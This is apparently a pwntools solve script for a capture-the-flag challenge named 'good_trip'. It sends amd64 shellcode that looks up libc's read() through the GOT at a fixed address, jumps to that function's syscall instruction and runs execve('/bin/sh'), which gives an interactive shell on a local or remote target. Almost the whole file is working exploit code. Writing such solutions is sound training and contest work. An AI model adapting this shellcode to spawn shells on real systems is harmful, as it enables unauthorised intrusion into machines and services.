from pwn import *
import sys

# python3 solve.py                 local binary with the system libc
# python3 solve.py <host> <port>   remote

exe = ELF("./good_trip", checksec=False)
offset = 15     # from read() to its syscall instruction, in the libc of the contest server


def conn():
    global offset
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    # this distance changes between libc versions, so look it up for the local run
    libc = exe.libc
    offset = libc.read(libc.sym['read'], 0x200).index(b'\x0f\x05')
    return process("./good_trip")


chall = conn()

payload = asm(f'''
                mov rdi, 0x1337131040
                xor rsi, rsi
                xor rdx, rdx
                mov rax, 0x403fc0
                mov rax, [rax]
                add rax, {offset}
                mov rbx, rax
                xor rax, rax
                mov rax, 0x3b
                jmp rbx
              ''', arch='amd64', os='linux')
# the code page is always at 0x1337131000, so "/bin/sh" ends up at 0x1337131040
while len(payload) < 0x40:
    payload += b'\x90'
payload += b'/bin/sh\x00'

chall.sendlineafter(b'code size >> ', str(0x1000).encode())
chall.sendlineafter(b'code >> ', payload)
chall.interactive()
